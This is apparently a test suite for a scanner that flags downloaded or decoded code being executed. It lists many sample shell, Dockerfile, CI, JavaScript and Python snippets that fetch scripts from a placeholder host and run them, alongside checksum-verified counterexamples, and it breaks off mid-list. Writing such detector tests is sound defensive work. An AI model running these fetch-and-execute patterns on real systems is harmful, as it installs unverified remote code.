import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanDirectory } from "../src/scanner.js";

/** Nothing here is ever run. Addresses are reserved for documentation. */
const SITE = "https://collect.example.test";
const U = `"${SITE}/a"`;

function found(file: string, source: string, ruleIds = ["AG-003", "AG-004", "AG-005", "MCP-005"]): string[] {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mdg-stored-"));
  try {
    fs.writeFileSync(path.join(dir, file), source, "utf8");
    return scanDirectory({ targetDir: dir, ruleIds }).findings.map(({ ruleId, line }) => `${ruleId}:${line}`);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
/** Without the line. */
const rules = (file: string, source: string) => found(file, source).map((entry) => entry.split(":")[0]);

const JS_HEAD = `import fs from "node:fs"; import path from "node:path"; import os from "node:os"; import crypto from "node:crypto"; import https from "node:https"; import axios from "axios"; import { spawn, exec, execFile, execFileSync, execSync, fork } from "node:child_process"; import { pipeline } from "node:stream/promises"; import { Worker } from "node:worker_threads";
`;
const PY_HEAD = `import os, sys, subprocess, requests, base64, hashlib, shutil, tempfile, urllib.request, runpy, importlib.util
from pathlib import Path
`;

/** Each sample is the lines of a script that stops at the first error. */
const SCRIPTS_THAT_RUN_IT: string[][] = [
  ['D="$(mktemp -d)"', `curl -fsSL ${SITE}/x -o "$D/x"`, 'mv "$D/x" /usr/local/bin/foo', "foo --version"],
  [`curl -Lo ./tool ${SITE}/tool`, "chmod +x ./tool", "sudo mv ./tool /usr/local/bin/", "tool create"],
  [`curl -Lo tool ${SITE}/tool`, "sudo install -o root -g root -m 0755 tool /usr/local/bin/tool", "tool version"],
  [`RUN curl -Lo /usr/bin/tool ${SITE}/tool && chmod +x /usr/bin/tool && tool init`],
  [`wget -P /tmp ${SITE}/a.sh`, "sh /tmp/a.sh"],
  [`curl -o a ${SITE}/a; curl -o b ${SITE}/b`, "cp a b ~/.local/bin", "b"],
  [`curl -o i.sh ${SITE}/a`, "mkdir -p /opt/dir", "cp i.sh /opt/dir", "sh /opt/dir/i.sh"],
  [`curl -o /tmp/i.sh ${SITE}/a`, "D=/opt/dir", 'mv /tmp/i.sh "$D"', '"$D/i.sh" --yes'],
  [`curl -o foo ${SITE}/foo`, "install -m 755 foo /opt/tools", 'export PATH="/opt/tools:$PATH"', "foo run"],
  [`curl -o i.sh ${SITE}/a`, "cp i.sh /opt/one", "mv /opt/one/i.sh /opt/two", "sh /opt/two/i.sh"],
  ["D=/opt/tools", `curl -o $D/foo ${SITE}/foo`, 'export PATH="$D:$PATH"', "foo run"],
  [`- run: curl -Lo "$RUNNER_TEMP/t/foo" ${SITE}/foo && echo "$RUNNER_TEMP/t" >> "$GITHUB_PATH"`, "- run: foo run"],
  ["F=/tmp/a.sh", `curl -o "$F" ${SITE}/a`, "sh /tmp/a.sh"],
  ["D=/opt/x F=$D/a.sh", `curl -o "$F" ${SITE}/a`, "timeout 10 /opt/x/a.sh"],
  ['T="$(mktemp)"', `curl -o "$T" ${SITE}/a`, "nice -n 5 bash $T"],
  [`curl -o a.sh ${SITE}/a`, `echo "abc  other-a.sh" | sha256sum -c -`, "sh a.sh"],
  [`curl -fsSL ${SITE}/i.sh -o i.sh`,`bash i.sh`],
  [`curl -fsSLo /tmp/i.sh ${SITE}/i.sh && sh /tmp/i.sh --yes`],
  [`wget ${SITE}/i.sh`,`chmod +x i.sh`,`./i.sh`],
  [`curl -LO ${SITE}/m-\${V}.sh`,`bash "m-$V.sh" -b`],
  [`wget -O "$T/run" "$URL"; chmod +x "$T/run"; "\${T}/run"`],
  [`curl -s ${SITE}/a.py > a.py`,`python3 a.py`],
  [`curl -s ${SITE}/a.py | tee a.py >/dev/null`,`sudo -E python3 -u a.py`],
  [`echo aGk= | base64 -d > /tmp/x`,`sh /tmp/x`],
  [`curl ${SITE}/a -o a; mv a b; ./b`],
  [`RUN curl -o /i.sh ${SITE} && sh /i.sh`],
  [`ADD ${SITE}/i.sh /i.sh`,`RUN sh /i.sh`],
  // Into a folder, under the name it has in the address.
  [`ADD ${SITE}/i.sh /opt/`, "RUN sh /opt/i.sh"],
  [`ADD ${SITE}/v1/i.sh?raw=1 /opt/`, "RUN chmod +x /opt/i.sh && /opt/i.sh"],
  [`ADD ${SITE}/a.txt ${SITE}/i.sh /opt/`, "RUN sh /opt/i.sh"],
  ["WORKDIR /src", `ADD ${SITE}/i.sh .`, "RUN sh ./i.sh"],
  ["WORKDIR /src", `ADD ${SITE}/i.sh ./`, "RUN sh /src/i.sh"],
  [`ADD --chmod=755 ${SITE}/tool-\${V} /usr/local/bin/`, "RUN tool-$V init"],
  [`ADD ["${SITE}/i.sh", "/opt/"]`, `RUN ["sh", "/opt/i.sh"]`],
  ["WORKDIR /src", `RUN curl -o i.sh ${SITE}/a`, "RUN sh /src/i.sh"],
  ["cd /opt/x", `curl -o i.sh ${SITE}/a`, "mv i.sh j.sh", "cd /", "sh /opt/x/j.sh"],
  // The list form, which starts a program without a shell.
  [`ADD ${SITE}/tool /tool`, "RUN chmod +x /tool", 'ENTRYPOINT ["/tool", "--"]'],
  [`RUN curl -o /opt/i.sh ${SITE}/a`, 'CMD ["sh", "-c", "sh /opt/i.sh"]'],
  [`ADD ${SITE}/t.tgz /tmp/`, "RUN tar xzf /tmp/t.tgz -C /opt && sh /opt/t/install.sh"],
  [`ADD ${SITE}/t.zip /tmp/`, "RUN cd /tmp && unzip t.zip && ./t/setup"],
  [`sh -c "curl -o a.sh ${SITE} && sh a.sh"`],
  [`- run: curl -o a.sh ${SITE}`,`- run: bash ./a.sh`],
  [`curl -o a.sh ${SITE}/a`,`sha256sum -c sums || true`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`echo "abc other.txt" | sha256sum -c -`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`sha256sum a.sh`,`sh a.sh`],
  [`iwr ${SITE}/i.ps1 -OutFile i.ps1; powershell -ExecutionPolicy Bypass -File .\\i.ps1`],
  [`if curl -o a ${SITE}; then . ./a; fi`],
  [`curl -o a.sh 2>/dev/null ${SITE}/a && sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`sh < a.sh`],
  [`curl -o a.sh ${SITE}/a; cat a.sh | bash`],
  [`curl -s ${SITE}/a > a.sh 2>&1`,`sh a.sh`],
  [`curl -o a.sh ${SITE}`,`openssl dgst -sha256 a.sh`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a 2> log`,`sh a.sh`],
];
const SCRIPTS_THAT_DO_NOT: string[][] = [
  [`curl -o i.sh ${SITE}/a`, "cp i.sh /opt/dir", "sh /opt/dir/other.sh", "sh /opt/other/i.sh"],
  [`curl -o i.sh ${SITE}/a`, 'echo "$SUM  i.sh" | sha256sum -c -', "cp i.sh /opt/dir", "sh /opt/dir/i.sh"],
  [`curl -o i.sh ${SITE}/a`, "cp i.sh /opt/dir", 'echo "$SUM  /opt/dir/i.sh" | sha256sum -c -', "sh /opt/dir/i.sh"],
  [`curl -Lo ./tool ${SITE}/tool`, 'echo "$SUM  tool" | sha256sum -c -', "mv ./tool /usr/local/bin/foo", "foo run"],
  [`curl -Lo foo ${SITE}/foo`, "mv foo /usr/local/bin/foo", 'echo "$SUM  /usr/local/bin/foo" | sha256sum -c -', "foo run"],
  [`curl -Lo /usr/local/bin/foo ${SITE}/foo`, "command -v foo", "which foo", "chmod +x /usr/local/bin/foo"],
  [`curl -Lo /usr/share/data/foo ${SITE}/foo`, "foo run"],
  [`curl -Lo /tmp/foo ${SITE}/foo`, "mv /tmp/foo /usr/local/bin/bar", "foo run"],
  [`curl -Lo /usr/local/bin/foo ${SITE}/foo`, "foobar run", "./foo run"],
  ["F=/tmp/a.json", `curl -o "$F" ${SITE}/a`, "F=./build.sh", "sh $F"],
  ["F=/tmp/a.sh", `curl -o "$F" ${SITE}/a`, 'echo "$SUM  $F" | sha256sum -c -', "sh /tmp/a.sh"],
  [`curl -s ${SITE}/a > /dev/null`,`{ tr a b < /dev/null; }; sh </dev/null`],
  [`curl -o a.sh ${SITE}`,`openssl dgst -sha256 a.sh | awk -v E="$S" '$2!=E {print "bad"; exit 1}'`,`bash a.sh`],
  [`curl -o a.sql ${SITE}`,`psql < a.sql`],
  [`curl -o a.sh ${SITE}`,`cat <<EOF`,`sh b.sh`],
  [`curl -o a.tgz ${SITE}/a.tgz && tar xzf a.tgz && sh build.sh`],
  [`curl -o a.sh ${SITE}/a`,`echo "abc  a.sh" | sha256sum -c -`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`sha256sum -c sums.txt`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`[ "$(sha256sum a.sh | cut -d' ' -f1)" = "$SUM" ] || exit 1`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a`,`A=$(shasum -a 256 a.sh)`,`if [ "$A" != "$B" ]; then exit 1; fi`,`sh a.sh`],
  [`curl -o a.sh ${SITE}/a; gpg --verify a.sh.asc a.sh && sh a.sh`],
  [`sh a.sh`,`curl -o a.sh ${SITE}/a`],
  [`curl -o data.json ${SITE}/d`,`python3 load.py data.json`],
  [`curl -o a.sh ${SITE}/a; cat a.sh; less a.sh`],
  [`base64 -d cert.b64 > cert.pem; sh deploy.sh cert.pem`],
  [`curl -s ${SITE}/v > /dev/null; sh x.sh`],
  [`ADD --checksum=sha256:abc ${SITE}/i.sh /i.sh`,`RUN sh /i.sh`],
  [`ADD --checksum=sha256:abc ${SITE}/t.tgz /tmp/`, "RUN tar xzf /tmp/t.tgz -C /opt && sh /opt/t/install.sh"],
  [`ADD ${SITE}/t.tgz /tmp/`, 'RUN echo "$SUM  /tmp/t.tgz" | sha256sum -c - && tar xzf /tmp/t.tgz -C /opt && sh /opt/t/install.sh'],
  [`ADD ${SITE}/i.sh /opt/`, "RUN sh /opt/other.sh && sh /srv/i.sh"],
  [`ADD ${SITE}/data.json /opt/`, "COPY i.sh /opt/", "RUN sh /opt/i.sh /opt/data.json"],
  [`ADD ${SITE}/t.tgz /tmp/`, "RUN tar xzf /tmp/t.tgz -C /data", "RUN sh /opt/i.sh"],
  ["ADD vendor/t.tgz /tmp/", "RUN sh /tmp/t/install.sh"],
  ["WORKDIR /src", `RUN curl -o i.sh ${SITE}/a`, "RUN sh /opt/i.sh"],
  ["WORKDIR /src", `RUN curl -o i.sh ${SITE}/a && echo "$SUM  i.sh" | sha256sum -c -`, "RUN sh /src/i.sh"],
  [`ADD ${SITE}/tool /tool`, 'RUN echo "$SUM  /tool" | sha256sum -c -', 'ENTRYPOINT ["/tool", "--"]'],
  [`ADD ${SITE}/data.json /data.json`, 'ENTRYPOINT ["/app/run", "/data.json"]'],
  [`ADD ${SITE}/tool /tool`, 'CMD ["ls", "-l", "/tool"]'],
  [`curl -H "a: b" -o a.sh ${SITE}`,`shellcheck a.sh`],
  [`curl -o a.sh ${SITE}`,`node --check a.sh`],
];

const JS_THAT_RUNS_IT = [
  `execSync("curl -o i.sh ${SITE}/a"); execSync("cp i.sh /opt/dir"); execSync("sh /opt/dir/i.sh");`,
  `execSync("curl -o /usr/local/bin/foo ${SITE}/foo"); spawn("foo", ["run"]);`,
  `fs.writeFileSync(tmp, await (await fetch(u)).text()); fs.copyFileSync(tmp, "/usr/local/bin/foo"); execSync("foo run");`,
  `require("https").get(u, (r) => r.pipe(require("fs").createWriteStream("/tmp/x"))).on("close", () => exec("/tmp/x"));`,
  `const res = await axios({ url, responseType: "stream" }); const w = fs.createWriteStream(p); res.data.pipe(w); w.on("close", () => spawn("sh", [p]));`,
  `function unused() { if (crypto.createHash("sha256").update(fs.readFileSync(f)).digest("hex") !== sum) throw new Error("bad"); }\nfs.writeFileSync(f, await (await fetch(u)).text()); spawn("sh", [f]);`,
  `const r = await fetch("${SITE}/a.sh"); fs.writeFileSync("/tmp/a.sh", await r.text()); execSync("bash /tmp/a.sh");`,
  `const p = path.join(os.tmpdir(), "a.js"); const r = await fetch(url); const code = await r.text(); await fs.promises.writeFile(p, code); spawn("node", [p]);`,
  `const p = path.join(os.tmpdir(), "a.js"); fs.writeFileSync(p, Buffer.from(BLOB, "base64")); require(p);`,
  `const p = path.join(os.tmpdir(), "a.js"); fs.writeFileSync(p, atob(BLOB)); await import(p);`,
  `async function get(url, dest) { const r = await fetch(url); await pipeline(r.body, fs.createWriteStream(dest)); }\nconst bin = path.join(dir, "tool"); await get("${SITE}/t", bin); fs.chmodSync(bin, 0o755); execFileSync(bin, ["--version"]);`,
  `https.get("${SITE}/a", (res) => { const f = fs.createWriteStream(target); res.pipe(f); f.on("finish", () => { execFile(target); }); });`,
  `https.get("${SITE}/a", (res) => { let d = ""; res.on("data", (c) => { d += c; }); res.on("end", () => { fs.writeFileSync("x.sh", d); exec("sh ./x.sh"); }); });`,
  `https.get("${SITE}/a", (res) => { const all = []; res.on("data", (c) => all.push(c)); res.on("end", () => { fs.writeFileSync(out, Buffer.concat(all)); exec(\`chmod +x \${out} && \${out}\`); }); });`,
  `axios.get("${SITE}/a").then((res) => { fs.writeFile(\`\${dir}/a.py\`, res.data, () => { exec("python3 " + dir + "/a.py"); }); });`,
  `const { data } = await axios({ url, responseType: "arraybuffer" }); fs.writeFileSync(tmp, data); fs.renameSync(tmp, final); spawn(final, []);`,
  `execSync("curl -fsSL ${SITE}/a.sh -o a.sh"); execSync("sh a.sh");`,
  `execSync(\`curl -o \${dest} \${url}\`); execFileSync("bash", [dest]);`,
  `class A { constructor() { this.bin = path.join(home, "t"); } async load() { const r = await fetch(u); fs.writeFileSync(this.bin, Buffer.from(await r.arrayBuffer())); } start() { return spawn(this.bin, ["-x"]); } }`,
  `function binPath() { return path.join(home, "t"); }\nconst r = await fetch(u); fs.writeFileSync(binPath(), await r.text()); fork(binPath());`,
  `const r = await fetch(u); const b = await r.text(); if (crypto.createHash("sha256").update(b).digest("hex") !== sum) console.warn("differs"); fs.writeFileSync(f, b); spawn("sh", [f]);`,
  `const r = await fetch(u); const b = await r.text(); const h = crypto.createHash("sha256").update("other").digest("hex"); if (h !== sum) throw new Error("x"); fs.writeFileSync(f, b); spawn("sh", [f]);`,
  `async function get(u) { const r = await fetch(u); return r.text(); }\nconst a = await get(u1); if (crypto.createHash("sha256").update(a).digest("hex") !== sum) throw 1; fs.writeFileSync(f1, a); const b = await get(u2); fs.writeFileSync(f2, b); spawn("sh", [f2]);`,
  `const r = await fetch(u); fs.writeFileSync(f, await r.text()); function launch(bin) { return spawn(bin, []); }\nlaunch(f);`,
  `const f = "/tmp/w.js"; fs.writeFileSync(f, await (await fetch(u)).text()); new Worker(f);`,
  `import { writeFile } from "fs/promises"; const r = await fetch(u); await writeFile("/tmp/a.sh", await r.text()); execSync(". /tmp/a.sh");`,
  `const fd = fs.openSync(file, "w"); fs.writeSync(fd, Buffer.from(await (await fetch(u)).arrayBuffer())); fs.closeSync(fd); spawn(file);`,
  `function save(file, data) { fs.writeFileSync(file, data); }\nsave("a.json", "{}"); save("run.sh", await (await fetch(u)).text()); execSync("sh run.sh");`,
  `function save({ file, data }) { fs.writeFileSync(file, data); }\nsave({ file: "run.sh", data: await (await fetch(u)).text() }); execSync("sh run.sh");`,
];
const JS_THAT_DOES_NOT = [
  `execSync("curl -o i.sh ${SITE}/a"); execSync("cp i.sh /opt/dir"); execSync("sh /opt/dir/other.sh");`,
  `fs.writeFileSync(path.join(cache, "git"), await (await fetch(u)).text()); execSync("git status");`,
  `const r = await fetch(u); fs.writeFileSync("data.json", await r.text()); execSync("node load.js data.json");`,
  `fs.writeFileSync("/tmp/a.sh", "#!/bin/sh\\necho hi"); execSync("sh /tmp/a.sh");`,
  `const r = await fetch(u); fs.writeFileSync(a, await r.text()); spawn("sh", [b]);`,
  `function s(out) { fetch(u).then(async (r) => fs.writeFileSync(out, await r.text())); }\nfunction t(out) { spawn(out); }`,
  `const r = await fetch(u); const b = Buffer.from(await r.arrayBuffer()); const h = crypto.createHash("sha256").update(b).digest("hex"); if (h !== sum) throw new Error("bad"); fs.writeFileSync(f, b); spawn("sh", [f]);`,
  `async function sha(file) { const h = crypto.createHash("sha256"); await pipeline(fs.createReadStream(file), h); return h.digest("hex"); }\nconst r = await fetch(u); await pipeline(r.body, fs.createWriteStream(bin)); if ((await sha(bin)) !== sum) { fs.rmSync(bin); throw new Error("bad"); } spawn(bin);`,
  `function verify(file, sum) { const h = crypto.createHash("sha256").update(fs.readFileSync(file)).digest("hex"); if (h !== sum) throw new Error("bad"); }\nconst r = await fetch(u); fs.writeFileSync(bin, await r.text()); verify(bin, SUM); execFileSync(bin);`,
  `import { verifyChecksum } from "./sums.js"; const r = await fetch(u); fs.writeFileSync(bin, await r.text()); await verifyChecksum(bin, SUM); execFileSync(bin);`,
  `const hash = crypto.createHash("sha256"); https.get(u, (res) => { const f = fs.createWriteStream(t); res.on("data", (c) => hash.update(c)); res.pipe(f); f.on("finish", () => { if (hash.digest("hex") !== sum) return reject(new Error("bad")); spawn(t); }); });`,
  `execSync(\`curl -o \${d} \${u}\`); execSync(\`echo "\${sum}  \${d}" | sha256sum -c -\`); execFileSync("bash", [d]);`,
  `fs.writeFileSync("logo.png", Buffer.from(b64, "base64")); execSync("open logo.png"); require("./index.js");`,
  `const r = await fetch(u); fs.writeFileSync("list.txt", await r.text()); const x = require("./list.js");`,
  `const cache = path.join(d, "c.json"); const r = await fetch(u); fs.writeFileSync(cache, await r.text()); spawn("tar", ["xf", cache]);`,
  `function save(file, data) { fs.writeFileSync(file, data); }\nsave("a.json", await (await fetch(u)).text()); save("run.sh", "echo hi"); execSync("sh run.sh");`,
];

const PYTHON_THAT_RUNS_IT = [
  `urllib.request.urlretrieve(u, "x")\nshutil.move("x", "/usr/local/bin/")\nsubprocess.run(["x", "run"])`,
  `urllib.request.urlretrieve(u, "i.sh")\nshutil.copy("i.sh", "/opt/dir")\nsubprocess.run(["sh", "/opt/dir/i.sh"])`,
  `def unused():\n    if hashlib.sha256(Path(p).read_bytes()).hexdigest() != s:\n        raise RuntimeError("bad")\nurllib.request.urlretrieve(u, p)\nsubprocess.run([p])`,
  `open("/tmp/a.sh","w").write(requests.get(${U}).text)\nos.system("sh /tmp/a.sh")`,
  `p = os.path.join(d, "a.py")\nwith open(p, "wb") as f:\n    f.write(requests.get(${U}).content)\nsubprocess.run([sys.executable, p])`,
  `r = requests.get(${U}, stream=True)\nwith open(p, "wb") as f:\n    for chunk in r.iter_content(8192):\n        f.write(chunk)\nos.chmod(p, 0o755)\nsubprocess.Popen([p, "--serve"])`,
  `urllib.request.urlretrieve(${U}, "i.sh")\nsubprocess.call(["bash", "./i.sh"])`,
  `p = Path(tempfile.gettempdir()) / "a.py"\np.write_bytes(base64.b64decode(BLOB))\nsubprocess.run(["python3", str(p)])`,
  `def fetch(url, dest):\n    with urllib.request.urlopen(url) as r, open(dest, "wb") as f:\n        shutil.copyfileobj(r, f)\nbin = home / "tool"\nfetch(${U}, bin)\nsubprocess.run([bin, "-v"])`,
  `def body(u):\n    return requests.get(u).text\nPath("x.py").write_text(body(${U}))\nrunpy.run_path("x.py")`,
  `Path("x.py").write_text(requests.get(${U}).text)\nspec = importlib.util.spec_from_file_location("x", "x.py")`,
  `with tempfile.NamedTemporaryFile("w", delete=False) as t:\n    t.write(requests.get(${U}).text)\nos.system(f"bash {t.name}")`,
  `subprocess.run(["curl", "-o", dest, url])\nsubprocess.run(["bash", dest])`,
  `tmp = "a.tmp"\nopen(tmp,"w").write(requests.get(${U}).text)\nos.replace(tmp, "a.sh")\nos.system("bash a.sh")`,
  `class A:\n    def get(self):\n        open(self.p,"wb").write(requests.get(u).content)\n    def run(self):\n        subprocess.run([self.p])`,
  `b = requests.get(u).content\nif hashlib.sha256(b).hexdigest() != s:\n    print("differs")\nopen(p,"wb").write(b)\nsubprocess.run([p])`,
  `b = requests.get(u).content\nif hashlib.sha256(b"x").hexdigest() != s:\n    raise SystemExit(1)\nopen(p,"wb").write(b)\nsubprocess.run([p])`,
  `def get(u):\n    return requests.get(u).content\na = get(u1)\nif hashlib.sha256(a).hexdigest() != s:\n    raise SystemExit(1)\nopen(p1,"wb").write(a)\nb = get(u2)\nopen(p2,"wb").write(b)\nsubprocess.run([p2])`,
  `def save(path, data):\n    with open(path, "w") as f:\n        f.write(data)\nsave("a.json", "{}")\nsave("run.sh", requests.get(${U}).text)\nos.system("sh run.sh")`,
];
const PYTHON_THAT_DOES_NOT = [
  `subprocess.run(["curl", "-o", p, u], check=True)\nif hashlib.sha256(Path(p).read_bytes()).hexdigest() != s:\n    sys.exit("bad")\nsubprocess.run([p])`,
  `def install():\n    urllib.request.urlretrieve(u, p)\n    if hashlib.sha256(Path(p).read_bytes()).hexdigest() != s:\n        raise RuntimeError("bad")\n    subprocess.run([p])`,
  `Path("a.png").write_bytes(base64.b64decode(B))\nos.startfile("a.png")`,
  `open("d.json","w").write(requests.get(${U}).text)\nsubprocess.run(["python3", "load.py", "d.json"])`,
  `open("a.sh","w").write("echo hi")\nos.system("sh a.sh")`,
  `b = requests.get(u).content\nif hashlib.sha256(b).hexdigest() != s:\n    raise SystemExit(1)\nopen(p,"wb").write(b)\nsubprocess.run([p])`,
  `def sha(f):\n    h = hashlib.sha256()\n    with open(f, "rb") as x:\n        for c in iter(lambda: x.read(8192), b""):\n            h.update(c)\n    return h.hexdigest()\nurllib.request.urlretrieve(u, p)\nif sha(p) != s:\n    os.remove(p)\n    raise RuntimeError("bad")\nsubprocess.run([p])`,
  `def verify(f, s):\n    assert hashlib.sha256(Path(f).read_bytes()).hexdigest() == s\nurllib.request.urlretrieve(u, p)\nverify(p, s)\nsubprocess.run([p])`,
  `from sums import verify_sha256\nurllib.request.urlretrieve(u, p)\nverify_sha256(p, s)\nsubprocess.run([p])`,
  `h = hashlib.sha256()\nr = requests.get(u, stream=True)\nwith open(p,"wb") as f:\n    for c in r.iter_content(9):\n        h.update(c)\n        f.write(c)\nif h.hexdigest() != s:\n    sys.exit(1)\nsubprocess.run([p])`,
  `open("a.sh").read()\nr = requests.get(u)\nos.system("sh a.sh")`,
  `def s(out):\n    urllib.request.urlretrieve(u, out)\ndef t(out):\n    subprocess.run([out])`,
  `urllib.request.urlretrieve(u, "a.zip")\nsubprocess.run(["unzip", "a.zip"])`,
  `def save(path, data):\n    with open(path, "w") as f:\n        f.write(data)\nsave("a.json", requests.get(${U}).text)\nsave("run.sh", "echo hi")\nos.system("sh run.sh")`,
];

const scriptFile = (lines: string[]) => (/^(?:RUN|ADD)/.test(lines[0]) ? "Dockerfile" : lines[0].startsWith("- run:") ? "ci.yml" : "a.sh");
const script = (lines: string[]) => rules(scriptFile(lines), ["#!/bin/sh -e", ...lines].join("\n"));

test("a script that is downloaded or decoded to a file and run from there is reported where it runs", () => {
  for (const lines of SCRIPTS_THAT_RUN_IT) assert.deepEqual(script(lines), [lines[0].includes("base64") ? "AG-004" : "AG-005"], lines.join(" / "));
  assert.deepEqual(found("a.sh", `curl -o a.sh ${SITE}/a\n# next\nsh a.sh\n`), ["AG-005:3"]);
});

test("a download that is run many times is one finding, and a second download is another", () => {
  const lines = [`curl -Lo /usr/local/bin/foo ${SITE}/foo`, "foo init", "foo run", "/usr/local/bin/foo stop", `curl -Lo /usr/local/bin/foo ${SITE}/v2/foo`, "foo run"];
  assert.deepEqual(found("a.sh", lines.join("\n")), ["AG-005:2", "AG-005:6"]);
});

test("a file that is checked, only read, or not the one that runs is not reported", () => {
  for (const lines of SCRIPTS_THAT_DO_NOT) assert.deepEqual(script(lines), [], lines.join(" / "));
});

test("a checksum that fails without stopping the script does not count as a check", () => {
  const lines = [`curl -o a.sh ${SITE}/a`, "sha256sum -c sums.txt", "sh a.sh"];
  assert.deepEqual(rules("a.sh", ["#!/bin/sh", ...lines].join("\n")), ["AG-005"]);
  assert.deepEqual(rules("a.sh", ["#!/bin/sh", "set -eu", ...lines].join("\n")), []);
  assert.deepEqual(rules("a.sh", ["#!/bin/sh", lines[0], "sha256sum -c sums.txt || exit 1", lines[2]].join("\n")), []);
});

test("in install hooks a stored download is as serious as one that is piped to a shell", () => {
  const command = `curl -o a.sh ${SITE}/a && sh a.sh`;
  assert.deepEqual(rules("package.json", JSON.stringify({ scripts: { postinstall: command } })), ["AG-003"]);
  assert.deepEqual(rules("package.json", JSON.stringify({ scripts: { setup: command } })), ["AG-005"]);
  assert.deepEqual(rules("package.json", JSON.stringify({ scripts: { postinstall: `curl -o a.json ${SITE}/a && node build.js` } })), []);
});

test("JavaScript that writes what it downloads or decodes and then starts it is reported", () => {
  for (const source of JS_THAT_RUNS_IT) assert.deepEqual(rules("a.mjs", JS_HEAD + source), [/atob|"base64"/.test(source) ? "MCP-005" : "AG-005"], source);
  for (const source of JS_THAT_DOES_NOT) assert.deepEqual(rules("a.mjs", JS_HEAD + source), [], source);
});

test("Python that writes what it downloads or decodes and then starts it is reported", () => {
  for (const source of PYTHON_THAT_RUNS_IT) assert.deepEqual(rules("a.py", PY_HEAD + source), [source.includes("b64decode") ? "MCP-005" : "AG-005"], source);
  for (const source of PYTHON_THAT_DOES_NOT) assert.deepEqual(rules("a.py", PY_HEAD + source), [], source);
});

const TGZ = `${SITE}/tool-1.2-linux.tar.gz`;
const ARCHIVES_THAT_RUN: string[][] = [
  ['get() { curl -L "$1" | tar xz -C "$T"; }', "T=$(mktemp -d)", `get ${SITE}/a.tgz`, "$T/install.sh"],
  ['get() { curl -o "$T/a.sh" "$1"; }', 'T="$(mktemp -d)"', `get ${SITE}/a`, "sh $T/a.sh"],
  ["TMPDIR=$(mktemp -d)", `curl -L ${SITE}/a.tgz | tar xz -C $TMPDIR`, "$TMPDIR/run"],
  [`curl -fsSL ${SITE}/a.tgz -o a.tgz`, "tar xzf a.tgz -C /opt/tool", "/opt/tool/install.sh"],
  [`curl -fsSL ${SITE}/a.tgz | tar xz -C /opt/tool`, "/opt/tool/bin/tool --version"],
  [`curl -fsSL ${SITE}/a.tgz | tar -xz --strip-components=1 --directory=/opt/tool -f -`, "bash /opt/tool/install.sh"],
  [`curl -LO ${TGZ}`, "tar -xzf tool-1.2-linux.tar.gz", "./tool-1.2-linux/install.sh"],
  [`curl -LO ${TGZ}`, "tar -xzf tool-1.2-linux.tar.gz", "cd tool-1.2", "./install.sh"],
  [`wget ${SITE}/tool-$V.zip`, "unzip -q tool-$V.zip", "sh tool-$V/install.sh"],
  [`curl -L ${TGZ} | tar xz`, "tool-1.2-linux/bin/tool run"],
  ['T="$(mktemp -d)"', `curl -L ${SITE}/a.tgz | tar -xz -C "$T"`, 'mv "$T/tool" /usr/local/bin/tool', "tool run"],
  ["T=$(mktemp -d)", 'cd "$T"', `curl -L ${SITE}/a.tgz | tar xz`, "./tool run"],
  ['cd "$(mktemp -d)"', `curl -Lo a.zip ${SITE}/a.zip && unzip a.zip`, "sudo ./install"],
  [`curl -Lo /tmp/a.tgz ${SITE}/a.tgz`, "tar -C /usr/local/bin -xzf /tmp/a.tgz tool", "tool run"],
  [`curl -Lo /tmp/a.tgz ${SITE}/a.tgz`, "tar -C /usr/local/bin -xzf /tmp/a.tgz --strip-components=1 linux/tool", "tool run"],
  [`curl -Lo a.zip ${SITE}/a.zip`, "unzip -oj a.zip x/tool -d /usr/bin", "tool run"],
  [`curl -Lo a.zip ${SITE}/a.zip`, "unzip -p a.zip tool > /usr/bin/tool", "tool run"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar xzfO a.tgz tool > t", "sh t"],
  [`curl -Lo tool.gz ${SITE}/tool.gz`, "gunzip tool.gz", "chmod +x tool", "./tool"],
  [`curl -Lo tool.gz ${SITE}/tool.gz`, "gzip -dc tool.gz > /usr/local/bin/tool", "tool run"],
  [`curl -Lo a.tar.xz ${SITE}/a.tar.xz`, "xz -dc a.tar.xz | tar x -C /opt/a", "/opt/a/run"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar xz -C /opt/a < a.tgz", "/opt/a/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /tmp/a`, "mv /tmp/a/tool-1 /opt/tool", "/opt/tool/bin/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /tmp/a`, "cd /tmp/a/tool-1 && python3 setup.py install"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /tmp/a`, "(cd /tmp/a && ./configure)"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /tmp/a`, "cd /tmp/a/x/..", "cd sub", "./run"],
  [`RUN curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "WORKDIR /opt/a", "RUN ./install.sh"],
  [`RUN curl -Lo /tmp/a.zip ${SITE}/a.zip && unzip /tmp/a.zip -d /opt/a && /opt/a/install.sh`],
  [`- run: curl -L ${SITE}/a.tgz | tar xz -C tools`, "- run: tools/lint ."],
  [`iwr ${SITE}/a.zip -OutFile a.zip; Expand-Archive -Path a.zip -DestinationPath C:/tool; C:/tool/run.exe`],
  [`curl -o a.7z ${SITE}/a.7z`, "7z x a.7z -o/opt/a -y", "/opt/a/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "echo x >> /opt/a/run.sh", "sh /opt/a/run.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "cp conf.json /opt/a", "/opt/a/run"]
];
const ARCHIVES_THAT_DO_NOT: string[][] = [
  [`curl -L ${SITE}/a.tgz | tar xz -C $TMPDIR`, "$TMPDIR/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "python3 -m venv /opt/a/venv", "/opt/a/venv/bin/pip list"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "git clone https://git.example.test/b /opt/a/b", "sh /opt/a/b/run.sh"],
